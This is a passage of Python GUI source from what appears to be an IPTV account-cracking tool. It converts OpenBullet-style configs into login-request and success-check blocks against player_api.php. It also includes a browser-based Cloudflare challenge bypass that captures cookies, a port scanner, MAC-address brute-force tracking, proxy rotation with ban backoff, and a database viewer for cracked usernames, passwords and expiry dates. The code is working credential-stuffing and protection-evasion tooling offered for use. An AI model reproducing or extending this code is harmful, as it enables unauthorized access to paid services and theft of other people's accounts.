        txt_out.pack(fill="both", expand=True, padx=10, pady=5)
        _add_clipboard_support(txt_out)
        def _load():
            fp = _filedialog.askopenfilename(filetypes=[("All Supported", "*.loli *.svb *.anom *.ob2 *.obm *.json *.txt"), ("JSON", "*.json"), ("All", "*.*")])
            if not fp: return
            with open(fp, "r", encoding="utf-8", errors="ignore") as f: raw = f.read()
            txt_in.delete("1.0", "end"); txt_in.insert("end", raw)
            if raw.strip().startswith('{'):
                txt_out.delete("1.0", "end"); txt_out.insert("end", raw)
                prog['value'] = 100; _scan()
            else: _convert(raw)
        def _convert(raw_code=None):
            raw = raw_code or txt_in.get("1.0", "end")
            if not raw.strip(): return
            prog['value'] = 5; win.update_idletasks()
            try:
                blocks = []
                request_pattern = re.compile(r'(?:REQUEST|BLOCK:HttpRequest)\s*(?:(GET|POST|PUT|DELETE)\s*)?"(http[^"]+)"(.*?)(?=(?:REQUEST|BLOCK:HttpRequest|KEYCHECK|BLOCK:KeyCheck|PARSE|BLOCK:Parse|$))', re.DOTALL | re.IGNORECASE)
                for m in request_pattern.finditer(raw):
                    method = (m.group(1) or 'GET').upper(); url = m.group(2); body_txt = m.group(3) or ''
                    headers = {}
                    for h in re.finditer(r'(?:HEADER|Header)\s*"([^":]+):\s*([^"\n]+)"?', body_txt, re.IGNORECASE):
                        headers[h.group(1).strip()] = h.group(2).strip()
                    body = ""
                    bm = re.search(r'(?:CONTENT|POST DATA|BODY)\s*"([^"]*)"', body_txt, re.IGNORECASE)
                    if bm: body = bm.group(1)
                    blocks.append({"type": "request", "method": method, "url": url, "headers": headers, "body": body, "timeout": 15})
                    prog['value'] = min(70, prog['value'] + 15); win.update_idletasks()
                kc_pattern = re.compile(r'(?:KEYCHECK|BLOCK:KeyCheck)(.*?)(?=(?:REQUEST|BLOCK:HttpRequest|PARSE|BLOCK:Parse|$))', re.DOTALL | re.IGNORECASE)
                for m in kc_pattern.finditer(raw):
                    succ = [s.group(1) for s in re.finditer(r'(?:STRING|KeyChain|SUCCESS)\s*"([^"]+)"', m.group(1), re.IGNORECASE)]
                    fail = [f.group(1) for f in re.finditer(r'(?:FAIL|FAILURE)\s*"([^"]+)"', m.group(1), re.IGNORECASE)]
                    if succ or fail: blocks.append({"type": "keycheck", "success": succ, "fail": fail})
                if not blocks:
                    blocks = [{"type": "request", "url": "http://{HOST}/player_api.php?username={USER}&password={PASS}", "method": "GET", "headers": {"User-Agent": "Mozilla/5.0"}, "body": "", "timeout": 15}, {"type": "keycheck", "success": ['"auth":1'], "fail": ['"auth":0']}]
                js = {"name": "Universal Converted Config", "blocks": blocks}
                txt_out.delete("1.0", "end"); txt_out.insert("end", _json.dumps(js, indent=4))
                prog['value'] = 100; _scan()
            except Exception as e: txt_out.insert("end", f"\nConversion error: {e}"); prog['value'] = 0
        def _scan():
            try: data = _json.loads(txt_out.get("1.0", "end").strip() or "{}")
            except Exception as e: issues_lbl.config(text=f"JSON error: {e}", fg=RED); return
            issues = []; blocks = data.get("blocks", [])
            if not blocks: issues.append("No blocks")
            if not any(b.get("type") == "request" for b in blocks): issues.append("No request block")
            if not any(b.get("type") == "keycheck" for b in blocks): issues.append("No keycheck")
            if issues: issues_lbl.config(text="[!] " + " | ".join(issues), fg=GOLD)
            else: issues_lbl.config(text="[OK] Config looks good", fg=GRN)
        def _autofix():
            try: data = _json.loads(txt_out.get("1.0", "end").strip() or "{}")
            except Exception: _messagebox.showerror("Err", "Cannot parse JSON"); return
            blocks = data.get("blocks") or []; fixed = 0
            for b in blocks:
                if not isinstance(b, dict): continue
                if b.get("type") == "request":
                    if not b.get("url"): b["url"] = "http://{HOST}/player_api.php?username={USER}&password={PASS}"; fixed += 1
                    if not b.get("method"): b["method"] = "GET"; fixed += 1
                    if not b.get("timeout"): b["timeout"] = 15; fixed += 1
            if not any(b.get("type") == "keycheck" for b in blocks): blocks.append({"type": "keycheck", "success": ['"auth":1'], "fail": ['"auth":0']}); fixed += 1
            data["blocks"] = blocks; txt_out.delete("1.0", "end"); txt_out.insert("end", _json.dumps(data, indent=4))
            issues_lbl.config(text=f"Fixed {fixed}", fg=GRN); _scan()
        def _save():
            c = txt_out.get("1.0", "end").strip()
            if c:
                fp = _filedialog.asksaveasfilename(defaultextension=".json")
                if fp:
                    with open(fp, "w", encoding="utf-8") as f: f.write(c)
                    _messagebox.showinfo("Saved", fp)
        def _test():
            c = txt_out.get("1.0", "end").strip()
            if not c: return
            try:
                custom_json_data = _json.loads(c)
                STATE['custom_json_data'] = custom_json_data
                scan_mode_var.set("custom")
                _nf_log("[+] Config loaded into scanner")
                win.destroy()
            except Exception as e: _messagebox.showerror("Err", str(e))
        bf = _tk.Frame(win, bg=BG); bf.pack(side="bottom", fill="x", pady=8)
        _tk.Button(bf, text="📂 UPLOAD", command=_load, bg=GRN, fg="white", font=("Segoe UI", 10, "bold")).pack(side="left", padx=4)
        _tk.Button(bf, text="🔄 CONVERT", command=lambda: _convert(), bg=GRN, fg="white", font=("Segoe UI", 10, "bold")).pack(side="left", padx=4)
        _tk.Button(bf, text="🔧 AUTOFIX", command=_autofix, bg=RED, fg="white", font=("Segoe UI", 10, "bold")).pack(side="left", padx=4)
        _tk.Button(bf, text="💾 SAVE", command=_save, bg=PANEL_HI, fg=CYAN, font=("Segoe UI", 10, "bold")).pack(side="left", padx=4)
        _tk.Button(bf, text="🧪 TEST", command=_test, bg=GOLD, fg="white", font=("Segoe UI", 10, "bold")).pack(side="left", padx=4)

    def _h_nodriver():
        win = _tk.Toplevel(root)
        win.title("🔓 Nodriver CF Bypass")
        win.geometry("820x700")
        win.configure(bg=BG)
        win.transient(root); win.lift(); win.focus_force()

        _tk.Label(win, text="🔓 NODRIVER CF BYPASS",
                  font=("Consolas", 16, "bold"), fg=CYAN, bg=BG).pack(pady=8)
        _tk.Label(win, text="Browser-based Cloudflare solver. Free. No Docker required.",
                  fg=DIM, bg=BG, font=MS).pack()

        # ── status banner ──
        sf = _tk.Frame(win, bg=PANEL_HI, bd=1, relief='solid')
        sf.pack(fill='x', padx=20, pady=6)
        inst_lbl = _tk.Label(sf, text="checking...", fg=GOLD, bg=PANEL_HI, font=MS)
        inst_lbl.pack(pady=3)
        en_lbl = _tk.Label(sf, text="", fg=DIM, bg=PANEL_HI, font=MS)
        en_lbl.pack(pady=3)

        # ── URL row ──
        uf = _tk.Frame(win, bg=BG)
        uf.pack(fill='x', padx=20, pady=4)
        _tk.Label(uf, text="Target URL:", fg=TEXT, bg=BG, font=("Consolas", 11)).pack(side='left')
        _nd_default = NODRIVER_CONFIG.get('url') or STATE.get('mac_portal') or STATE.get('portal') or ''
        _nd_url_var = _tk.StringVar(value=_nd_default)
        _tk.Entry(uf, textvariable=_nd_url_var, bg=BG2, fg=CYAN,
                  font=("Consolas", 11), insertbackground=CYAN).pack(side='left', fill='x', expand=True, padx=5)

        # ── options ──
        of = _tk.Frame(win, bg=BG)
        of.pack(fill='x', padx=20, pady=2)
        headless_var = _tk.BooleanVar(value=NODRIVER_CONFIG.get('headless', True))
        _tk.Checkbutton(of, text="Headless  (no browser window, faster)",
                        variable=headless_var, fg=CYAN, bg=BG, selectcolor=BG2,
                        font=MS, activebackground=BG, activeforeground=CYAN).pack(side='left')

        # ── live log ──
        _nd_log = _tk.Text(win, bg=BG2, fg=GRN, font=("Consolas", 11), height=16)
        _nd_log.pack(fill="both", expand=True, padx=20, pady=4)
        _add_clipboard_support(_nd_log)

        def _nd_logger(msg):
            try:
                ts = _dt.datetime.now().strftime('%H:%M:%S')
                _nd_log.insert('end', f"[{ts}] {msg}\n")
                _nd_log.see('end')
            except Exception:
                pass

        def _refresh_status():
            try:
                import importlib as _importlib
                _importlib.import_module('nodriver')
                NODRIVER_CONFIG['installed'] = True
                inst_lbl.config(text="✓ nodriver is INSTALLED", fg=GRN)
            except ImportError:
                NODRIVER_CONFIG['installed'] = False
                inst_lbl.config(text="✗ nodriver NOT installed — click INSTALL NODRIVER", fg=RED)
            except Exception as e:
                inst_lbl.config(text=f"? status error: {e}", fg=GOLD)
            if NODRIVER_CONFIG.get('enabled'):
                en_lbl.config(text="Status: ✅ ENABLED", fg=GRN)
            else:
                en_lbl.config(text="Status: ◌ DISABLED", fg=DIM)

        def _install():
            _nd_logger("[*] pip install nodriver...")
            def _w():
                try:
                    _subprocess.check_call(
                        [sys.executable, '-m', 'pip', 'install', '--quiet', 'nodriver'],
                        timeout=240,
                        stdout=_subprocess.DEVNULL,
                        stderr=_subprocess.PIPE,
                    )
                    _nd_logger("[+] nodriver installed OK")
                    try:
                        root.after(0, _refresh_status)
                    except Exception:
                        pass
                except Exception as e:
                    _nd_logger(f"[!] Install failed: {e}")
                    _nd_logger("[!] Try: pip install nodriver")
            _threading.Thread(target=_w, daemon=True).start()

        def _test_bypass():
            url = _nd_url_var.get().strip()
            if not url:
                _nd_logger("[!] Enter a target URL first")
                return
            if '://' not in url:
                url = 'http://' + url
            _nd_logger(f"[*] Testing nodriver → {url}")
            headless = headless_var.get()
            def _run():
                try:
                    import importlib as _importlib
                    _uc = _importlib.import_module('nodriver')
                except ImportError:
                    _nd_logger("[!] nodriver is NOT installed. Click INSTALL first.")
                    return
                import asyncio
                async def _go():
                    browser = None
                    try:
                        browser = await _uc.start(headless=headless)
                        _nd_logger("[*] Browser started")
                        page = await browser.get(url)
                        _nd_logger("[*] Waiting 10s for CF resolution...")
                        await page.sleep(10)
                        html = await page.get_content() or ''
                        _nd_logger(f"[+] Got {len(html)} bytes")
                        low = html.lower()
                        if ('just a moment' in low or 'cf-browser-verification' in low
                                or 'checking your browser' in low):
                            _nd_logger("[!] CF challenge still present — waiting 20s more...")
                            await page.sleep(20)
                            html = await page.get_content() or ''
                            _nd_logger(f"[+] Now {len(html)} bytes")
                        try:
                            title = await page.evaluate('document.title') or ''
                            _nd_logger(f"[+] Page title: {str(title)[:120]}")
                        except Exception:
                            pass
                        try:
                            cookies = await browser.cookies.get_all()
                            _nd_logger(f"[+] Captured {len(cookies)} cookies")
                            for c in cookies[:8]:
                                _nd_logger(f"    {c.name}={str(c.value or '')[:40]}")
                        except Exception as e:
                            _nd_logger(f"[!] Cookie err: {e}")
                        _nd_logger("[+] TEST COMPLETED SUCCESSFULLY")
                    except Exception as e:
                        _nd_logger(f"[!] Error: {type(e).__name__}: {e}")
                    finally:
                        try:
                            if browser is not None:
                                browser.stop()
                        except Exception:
                            pass
                try:
                    asyncio.run(_go())
                except RuntimeError:
                    loop = asyncio.new_event_loop()
                    asyncio.set_event_loop(loop)
                    try:
                        loop.run_until_complete(_go())
                    finally:
                        loop.close()
            _threading.Thread(target=_run, daemon=True).start()

        def _enable():
            NODRIVER_CONFIG['enabled'] = True
            NODRIVER_CONFIG['headless'] = bool(headless_var.get())
            NODRIVER_CONFIG['url'] = _nd_url_var.get().strip()
            _nodriver_save()
            _nd_logger(f"[+] Nodriver ENABLED (headless={headless_var.get()})")
            try:
                _nf_log("[+] Nodriver enabled for CF bypass")
            except Exception:
                pass
            _refresh_status()

        def _disable():
            NODRIVER_CONFIG['enabled'] = False
            _nodriver_save()
            _nd_logger("[+] Nodriver DISABLED")
            try:
                _nf_log("[+] Nodriver disabled")
            except Exception:
                pass
            _refresh_status()

        def _save_cfg():
            NODRIVER_CONFIG['url'] = _nd_url_var.get().strip()
            NODRIVER_CONFIG['headless'] = bool(headless_var.get())
            _nodriver_save()
            _nd_logger("[+] Settings saved")

        bf = _tk.Frame(win, bg=BG)
        bf.pack(fill='x', padx=20, pady=8)
        _tk.Button(bf, text="📥 INSTALL NODRIVER", command=_install,
                   bg=YEL, fg="white", font=("Segoe UI", 10, "bold")).pack(side='left', padx=3)
        _tk.Button(bf, text="🧪 TEST BYPASS", command=_test_bypass,
                   bg=GRN, fg="white", font=("Segoe UI", 10, "bold")).pack(side='left', padx=3)
        _tk.Button(bf, text="💾 SAVE", command=_save_cfg,
                   bg=PANEL_HI, fg=CYAN, font=("Segoe UI", 10, "bold")).pack(side='left', padx=3)
        _tk.Button(bf, text="✅ ENABLE", command=_enable,
                   bg=GRN, fg="white", font=("Segoe UI", 10, "bold")).pack(side='left', padx=3)
        _tk.Button(bf, text="❌ DISABLE", command=_disable,
                   bg=RED, fg="white", font=("Segoe UI", 10, "bold")).pack(side='left', padx=3)
        _tk.Button(bf, text="✖ CLOSE", command=win.destroy,
                   bg=PANEL_HI, fg=TEXT, font=("Segoe UI", 10, "bold")).pack(side='right', padx=3)

        _refresh_status()
        _nd_logger("[*] Nodriver dialog ready")
        if not NODRIVER_CONFIG.get('installed'):
            _nd_logger("[!] nodriver not installed — click INSTALL NODRIVER first.")
        else:
            _nd_logger("[+] nodriver installed and ready to test.")

    def _h_port_scanner_tool():
        win = _tk.Toplevel(root)
        win.title("Advanced Port Scanner")
        win.geometry("600x500")
        win.configure(bg=BG)
        win.transient(root); win.lift(); win.focus_force()
        
        _tk.Label(win, text="🔍 PORT SCANNER", font=("Consolas", 16, "bold"), fg=CYAN, bg=BG).pack(pady=10)
        
        top = _tk.Frame(win, bg=BG)
        top.pack(fill="x", padx=20, pady=5)
        _tk.Label(top, text="Host/IP:", fg=TEXT, bg=BG, font=("Consolas", 11)).pack(side="left")
        host_var = _tk.StringVar()
        e = _tk.Entry(top, textvariable=host_var, bg=BG2, fg=GRN, font=MS)
        e.pack(side="left", fill="x", expand=True, padx=5)
        
        if portal_a_var.get(): host_var.set(portal_a_var.get().split(':')[0])
        elif mac_var.get(): host_var.set(mac_var.get().split(':')[0])
        
        out = _tk.Text(win, bg=BG2, fg=GRN, font=("Consolas", 11))
        out.pack(fill="both", expand=True, padx=20, pady=10)
        _add_clipboard_support(out)
        
        def _do_scan():
            host = host_var.get().strip()
            if not host: return
            host = host.replace('http://','').replace('https://','').split('/')[0].split(':')[0]
            out.delete("1.0", "end")
            out.insert("end", f"Scanning {host}...\n")
            win.update()
            def _w():
                try:
                    ports = _port_scan(host, timeout=1.0)
                    if ports:
                        win.after(0, lambda: out.insert("end", f"\nOpen ports: {ports}\n"))
                    else:
                        win.after(0, lambda: out.insert("end", "\nNo open common ports found.\n"))
                except Exception as e:
                    win.after(0, lambda: out.insert("end", f"\nError: {e}\n"))
            _threading.Thread(target=_w, daemon=True).start()
            
        _tk.Button(top, text="🔍 SCAN", command=_do_scan, bg=GRN, fg="white", font=("Segoe UI", 10, "bold")).pack(side="left")

    def _h_tools():
        tw = _tk.Toplevel(root)
        tw.title("🛠 NIGHTFALL TOOLS")
        tw.geometry("500x650")
        tw.configure(bg=BG)
        try: tw.transient(root)
        except Exception: pass
        
        _tk.Label(tw, text="🛠 ULTIMATE TOOLS", fg=CYAN, bg=BG, font=("Courier New", 16, "bold")).pack(pady=10)
        
        canvas = _tk.Canvas(tw, bg=BG, highlightthickness=0)
        scroll = _tk.Scrollbar(tw, orient="vertical", command=canvas.yview)
        frame = _tk.Frame(canvas, bg=BG)
        frame.bind("<Configure>", lambda e: canvas.configure(scrollregion=canvas.bbox("all")))
        canvas.create_window((0, 0), window=frame, anchor="nw")
        canvas.configure(yscrollcommand=scroll.set)
        canvas.pack(side="left", fill="both", expand=True, padx=10, pady=5)
        scroll.pack(side="right", fill="y")
        
        def add_btn(label, color, cmd):
            _tk.Button(frame, text=label, bg=color, fg="white", font=("Segoe UI", 10, "bold"), anchor="w", padx=15, pady=6, command=cmd).pack(fill="x", pady=2)

        def _copy_hits(fpath):
            try:
                if _C.path.exists(fpath):
                    with open(fpath, 'r', encoding='utf-8') as f:
                        root.clipboard_clear()
                        root.clipboard_append(f.read())
                    _nf_log(f"[+] Copied {_C.path.basename(fpath)} to clipboard")
                else:
                    _nf_log("[!] No hits file found yet.")
            except Exception as e:
                _nf_log(f"Copy err: {e}")
                
        def _open_db():
            dw = _tk.Toplevel(root)
            dw.title("Hit Database")
            dw.geometry("900x500")
            dw.configure(bg=BG)
            cols = ('ts','mode','portal','username','password','mac','expiry','score')
            tree = _ttk.Treeview(dw, columns=cols, show='headings')
            for c in cols:
                tree.heading(c, text=c.upper())
                tree.column(c, width=100)
            tree.pack(fill='both', expand=True, padx=10, pady=10)
            def _load():
                for r in tree.get_children(): tree.delete(r)
                try:
                    with _DB_LOCK:
                        conn = _sqlite3.connect(_DB_PATH); cur = conn.cursor()
                        cur.execute("SELECT ts,mode,portal,username,password,mac,expiry,score FROM hits ORDER BY id DESC")
                        for r in cur.fetchall(): tree.insert('', 'end', values=r)
                        conn.close()
                except Exception as e: _nf_log(f"DB err: {e}")
            _tk.Button(dw, text="REFRESH", command=_load, bg=GRN, fg="white", font=("Segoe UI", 9, "bold")).pack(pady=5)
            _load()

        add_btn("📋 Copy M3U Hits to Clipboard", "#4b0082", lambda: _copy_hits(STATE.get('hit_file','')))
        add_btn("📋 Copy MAC Hits to Clipboard", "#4b0082", lambda: _copy_hits(STATE.get('mac_hit_file','')))
        add_btn("📊 Hit Database Viewer", "#006400", _open_db)
        add_btn("🧹 Combo Cleaner", "#006400", _h_combo_cleaner) 
        add_btn("🐞 Debugger", "#ff00ff", _h_debugger)
        add_btn("🔓 Nodriver CF Bypass Setup", "#8b0000", _h_nodriver)
        add_btn("🔍 Advanced Port Scanner", "#006400", _h_port_scanner_tool)
        add_btn("❌ Close Tools", "#8b0000", tw.destroy)

    def _h_settings():
        sw = _tk.Toplevel(root)
        sw.title("⚙ SETTINGS")
        sw.geometry("420x540")
        sw.configure(bg=BG)
        try: sw.transient(root)
        except Exception: pass
        
        _tk.Label(sw, text="⚙ SETTINGS", fg=CYAN, bg=BG, font=("Courier New", 16, "bold")).pack(pady=10)
        
        def _toggle_radar():
            STATE['radar_on'] = not STATE.get('radar_on', True)
            _nf_log(f"Radar {'ON' if STATE['radar_on'] else 'OFF'}")
            
        def _toggle_debug():
            STATE['debug_mode'] = not STATE.get('debug_mode', False)
            _nf_log(f"Debugger {'ON' if STATE['debug_mode'] else 'OFF'}")
            
        # ── THEME SELECTOR ──
        _tk.Label(sw, text="🎨 UI THEME", fg=GOLD, bg=BG, font=MB).pack(pady=(10, 2))
        theme_var = _tk.StringVar(value=STATE.get('theme', 'Nightfall'))
        theme_combo = _ttk.Combobox(sw, textvariable=theme_var, values=list(THEMES.keys()), state='readonly', width=22, font=MS)
        theme_combo.pack(pady=5)
        
        def _apply_theme(*a):
            old_t = STATE.get('theme', 'Nightfall')
            new_t = theme_var.get()
            if old_t != new_t:
                apply_theme_live(root, old_t, new_t)
                STATE['theme'] = new_t
                save_theme(new_t)
                _nf_log(f"Theme changed to {new_t}")
        theme_var.trace_add('write', _apply_theme)

        _tk.Button(sw, text="📡 Toggle Radar ON/OFF", command=_toggle_radar, bg="#4b0082", fg="white", font=("Segoe UI", 10, "bold"), width=25).pack(pady=5)
        _tk.Button(sw, text="🐞 Toggle Live Debugger", command=_toggle_debug, bg="#ff00ff", fg="white", font=("Segoe UI", 10, "bold"), width=25).pack(pady=5)
        _tk.Button(sw, text="🎵 Custom MP3 Sounds", command=_h_sounds, bg="#4b0082", fg="white", font=("Segoe UI", 10, "bold"), width=25).pack(pady=5)
        _tk.Button(sw, text="🔄 Check for Updates", command=_h_update, bg="#006400", fg="white", font=("Segoe UI", 10, "bold"), width=25).pack(pady=5)
        _tk.Button(sw, text="🔇 Mute/Unmute", command=_h_mute, bg="#8b0000", fg="white", font=("Segoe UI", 10, "bold"), width=25).pack(pady=5)
        _tk.Button(sw, text="✖ Clear Logs", command=_h_clear, bg="#b8860b", fg="white", font=("Segoe UI", 10, "bold"), width=25).pack(pady=5)
        _tk.Button(sw, text="❌ Close", command=sw.destroy, bg="#8b0000", fg="white", font=("Segoe UI", 10, "bold"), width=25).pack(pady=20)

    # BOTTOM BUTTONS
    # ═══════════════════════════════════════════════════════════════
    nf_pill(ib, "▶ FIRE", gui_fire, fg=GRN, w=11).pack(side='left', padx=2, fill='y')
    nf_pill(ib, "⏸ STANDBY", gui_standby, fg=YEL, w=11).pack(side='left', padx=2, fill='y')
    nf_pill(ib, "⏹ ABORT", gui_abort, fg=RED, w=10).pack(side='left', padx=2, fill='y')
    nf_pill(ib, "▶ RESUME", gui_resume, fg=GRN, w=10).pack(side='left', padx=2, fill='y')
    
    nf_pill(ib, "📁 M3U HITS", lambda: _open_folder(hits_dir()), fg=CYAN, w=11).pack(side='left', padx=2, fill='y')
    nf_pill(ib, "🪖 MAC HITS", lambda: _open_folder(mac_hits_dir()), fg=MAG, w=11).pack(side='left', padx=2, fill='y')
    nf_pill(ib, "🔍 PORT SCAN", _h_port, fg=YEL, w=11).pack(side='left', padx=2, fill='y')
    nf_pill(ib, "🎯 AUTO COMBO", _h_combo, fg=GOLD, w=12).pack(side='left', padx=2, fill='y')
    
    nf_pill(ib, "🛠 TOOLS", _h_tools, fg=ORG, w=10).pack(side='left', padx=2, fill='y')
    nf_pill(ib, "⚙ SETTINGS", _h_settings, fg=BLU, w=11).pack(side='left', padx=2, fill='y')
    
    nf_pill(ib, "❌ EXIT", lambda: (_do_exit(), root.destroy()), fg=RED, w=8).pack(side='right', padx=2, fill='y')

    # ═══════════════════════════════════════════════════════════════
    # RADAR DRAWING
    # ═══════════════════════════════════════════════════════════════
    def _draw_radar():
        try:
            radar_canvas.delete('all')
            w = max(200, radar_canvas.winfo_width() or 500)
            h = max(200, radar_canvas.winfo_height() or 400)
            cx, cy = w // 2, h // 2
            R = min(w, h) // 2 - 30
            now = _time.time()
            # Hex rings
            for scale, wd, col in ((0.33, 1, '#1a1a3a'),
                                   (0.66, 1, '#2a2a4a'), (1.0, 2, CYAN)):
                r = R * scale
                pts = []
                for i in range(6):
                    a = _math.radians(60 * i - 90)
                    pts.extend([cx + r * _math.cos(a), cy + r * _math.sin(a)])
                radar_canvas.create_polygon(
                    pts, fill='', outline=col, width=wd)
            # Spokes
            for i in range(6):
                a = _math.radians(60 * i - 90)
                radar_canvas.create_line(cx, cy,
                                         cx + R * _math.cos(a),
                                         cy + R * _math.sin(a),
                                         fill='#1a1a3a', width=1)
            # Cardinal
            for i, lbl in enumerate(('N', 'NE', 'SE', 'S', 'SW', 'NW')):
                a = _math.radians(60 * i - 90)
                lx = cx + (R + 18) * _math.cos(a)
                ly = cy + (R + 18) * _math.sin(a)
                radar_canvas.create_text(lx, ly, text=lbl, fill=CYAN, font=MB)
            # Sweep
            angle = (now * 130) % 360
            for i in range(25):
                a2 = _math.radians(angle - i * 3.5)
                b = max(0, 200 - i * 8)
                col = f"#{0:02x}{b:02x}{b:02x}"
                ex = cx + R * _math.cos(a2)
                ey = cy + R * _math.sin(a2)
                radar_canvas.create_line(cx, cy, ex, ey, fill=col, width=1)
            arad = _math.radians(angle)
            sx = cx + R * _math.cos(arad)
            sy = cy + R * _math.sin(arad)
            radar_canvas.create_line(cx, cy, sx, sy, fill=CYAN, width=3)
            # Blips
            try:
                blips, flash = radar_get_blips()
            except Exception:
                blips, flash = [], 0
            for b in blips:
                ba, bd, _bts, _bexp, is_hit = b
                brad = _math.radians(ba)
                px = cx + int(bd * R * _math.cos(brad))
                py = cy + int(bd * R * _math.sin(brad))
                if is_hit:
                    radar_canvas.create_rectangle(px - 6, py - 6, px + 6, py + 6,
                                                  outline=RED, width=2)
                    radar_canvas.create_rectangle(px - 3, py - 3, px + 3, py + 3,
                                                  outline=YEL, width=1)
                else:
                    radar_canvas.create_oval(
                        px - 3, py - 3, px + 3, py + 3, outline=BLU)
            # Center
            radar_canvas.create_polygon(
                cx - 10, cy, cx - 5, cy - 9, cx + 5, cy - 9, cx + 10, cy,
                cx + 5, cy + 9, cx - 5, cy + 9,
                fill='', outline=CYAN, width=2)
            if flash > now:
                radar_canvas.create_text(w // 2, 20, text="⚡ CONTACT ⚡",
                                         fill=RED, font=("Consolas", 14, "bold"))
            with STATE_LOCK:
                running = STATE.get('running')
            txt = "◉ SCANNING" if running else "◌ STANDBY"
            col = GRN if running else YEL
            radar_canvas.create_text(
                cx, cy + R + 30, text=txt, fill=col, font=MB)
        except Exception:
            pass

    # ═══════════════════════════════════════════════════════════════
    # TICK LOOP
    # ═══════════════════════════════════════════════════════════════
    def _tick():
        try:
            with STATE_LOCK:
                st = STATE.copy()
            now = _dt.datetime.now()
            clock_var.set(now.strftime("%H:%M:%S"))
            _ban_badge = ''
            try:
                with _BAN_LOCK:
                    if _BAN_STATE:
                        _max_backoff = max((s['backoff_until'] - _time.time())
                                           for s in _BAN_STATE.values())
                        _n_banned = sum(1 for s in _BAN_STATE.values()
                                        if s['backoff_until'] > _time.time())
                        if _n_banned > 0:
                            _ban_badge = f" · ⚠{_n_banned}BANNED({ _max_backoff:.0f}s)"
            except Exception:
                pass
            status_hdr.set((f"◉ {st.get('status', 'ACTIVE')[:14]}"
                           if st.get('running')
                           else f"◌ {st.get('status', 'STANDBY')[:14]}") + _ban_badge)
            try:
                status_lbl.configure(bg=CYAN if not st.get('running') else GRN)
            except Exception:
                pass
            cf_hdr.set(f"☁ CF:{'ON' if st.get('cs_enabled') else 'OFF'}")
            vpn_hdr.set(f"🛡 VPN:{'ON' if st.get('vpn_enabled') else 'OFF'}")
            try:
                cpm_var.set(str(_cpm_value()))
            except Exception:
                cpm_var.set("0")
            hits_var.set(str(st.get('hits', 0)))
            tot = st.get('total', 0)
            chk_var.set(f"{st.get('checked', 0)}/{'∞' if tot > 1e9 else tot}")
            err_var.set(str(st.get('errors', 0)))
            el = _time.time() - st.get('start_time',
                                       _time.time()) if st.get('start_time') else 0
            try:
                eta_var.set(
                    str(_calculate_eta(st.get('checked', 0), st.get('total', 0), el))[:8])
            except Exception:
                eta_var.set("—")
            pct = min(100.0, st.get('checked', 0) / tot * 100) if tot else 0
            try:
                prog_var.set(
                    f"PROGRESS: { pct:.2f}%   ·   UPTIME: { _fmt_time(el)}")
            except Exception:
                pass
            try:
                pw = prog_canvas.winfo_width() or 200
                prog_canvas.delete('all')
                prog_canvas.create_rectangle(
                    0, 0, pw, 10, fill='#1a1a3a', outline='')
                prog_canvas.create_rectangle(
                    0, 0, int(pw * pct / 100), 10, fill=CYAN, outline='')
                prog_canvas.create_rectangle(
                    0, 0, int(pw * pct / 100), 3, fill='#ffffff', outline='')
            except Exception:
                pass
            now_var.set(f"NOW: {str(st.get('current_combo', '—'))[:80]}")
            try:
                mac_stats_var.set(
                    f"MAC Q:{MAC_QUEUE.qsize()} · SEEN:{len(_MAC_SEEN)} · "
                    f"OUIs:{len(MAC_OUI_SELECTED)} · TGT:{st.get('mac_gen_target', 0) or '∞'}")
            except Exception:
                pass
            if STATE.get('radar_on', True):
                _draw_radar()
            # Feeds — proper M3U / MAC split with expiry
            try:
                _hl = _hit_log_get()
                m3u_feed.delete('1.0', 'end')
                for row in _hl[-24:]:
                    ts, u, p, e, mode = row
                    if str(mode).upper() != 'M3U':
                        continue
                    t = _dt.datetime.fromtimestamp(ts).strftime("%H:%M:%S")
                    m3u_feed.insert('end', f"[{t}] ✓ {u}:{p} | EXP: {e}\n")
            except Exception:
                pass
            try:
                _mr = _mac_recent_get()
                mac_feed.delete('1.0', 'end')
                for row in _mr[-12:]:
                    ts, macaddr, status, exp = row
                    t = _dt.datetime.fromtimestamp(ts).strftime("%H:%M:%S")
                    marker = '✓' if str(status).upper() == 'HIT' else '·'
                    mac_feed.insert('end', f"[{t}] {marker} {macaddr} | EXP: {exp}\n")
            except Exception:
                pass
            try:
                errs = _err_get()[-10:]
                err_feed.delete('1.0', 'end')
                for ts, e in errs:
                    t = _dt.datetime.fromtimestamp(ts).strftime("%H:%M:%S")
                    err_feed.insert('end', f"[{t}] {e[:60]}\n")
            except Exception:
                pass
            # Banner rotation
            if int(_time.time()) % 12 == 0:
                try:
                    i = (int(_time.time() / 12)) % len(MILITARY_BANNER_LINES)
                    banner_var.set(MILITARY_BANNER_LINES[i][:110])
                except Exception:
                    pass
            _refresh_proxy_count()
            try:
                _all = _stats_get_all()
                if _all:
                    stats_text.delete('1.0', 'end')
                    for _pk, _sv in sorted(_all.items())[:4]:
                        _ck = _sv.get('checked', 0)
                        _h = _sv.get('hits', 0)
                        _e = _sv.get('errors', 0)
                        _rate = (_h / _ck * 100) if _ck > 0 else 0
                        stats_text.insert('end',
                                          f"{_pk[:28]:<28}  chk:{_ck:<7} hit:{_h:<5} "
                                          f"err:{_e:<5} {_rate:5.1f}%\n")
            except Exception:
                pass
        except Exception:
            pass
        try:
            root.after(200, _tick)
        except Exception:
            pass

    # ═══════════════════════════════════════════════════════════════
    # KEYBOARD
    # ═══════════════════════════════════════════════════════════════
    try:
        def _defocus(): return not isinstance(root.focus_get(), (_tk.Entry, _tk.Text))
        root.bind('<Key-s>', lambda e: gui_fire() if _defocus() else None)
        root.bind('<Key-x>', lambda e: gui_abort() if _defocus() else None)
        root.bind('<Key-p>', lambda e: gui_standby() if _defocus() else None)
        root.bind('<Key-c>', lambda e: gui_resume() if _defocus() else None)
        root.bind('<Key-q>', lambda e: (_do_exit(), root.destroy()))
    except Exception:
        pass

    # ═══════════════════════════════════════════════════════════════
    # BOOT
    # ═══════════════════════════════════════════════════════════════
    try:
        _threading.Thread(target=lambda: (init_sound_system(), play_startup_sound()),
                          daemon=True).start()
    except Exception:
        pass
    try:
        _threading.Thread(target=_proxy_health_loop, daemon=True,
                          name="proxy-health").start()
    except Exception:
        pass
    _start_enrichment_workers(n=8)
    try:
        _start_retry_worker()
    except Exception:
        pass
    try:
        _n_cc = _load_country_cache()
        if _n_cc > 0:
            _nf_log(f"Proxy country cache: {_n_cc} entries loaded")
    except Exception:
        pass
    try:
        _threading.Thread(target=_country_cache_saver_loop, daemon=True,
                          name="country-save").start()
    except Exception:
        pass
    _n_loaded = _dedup_load()
    if _n_loaded > 0:
        _nf_log(f"Dedup: {_n_loaded} previously-seen hits loaded")
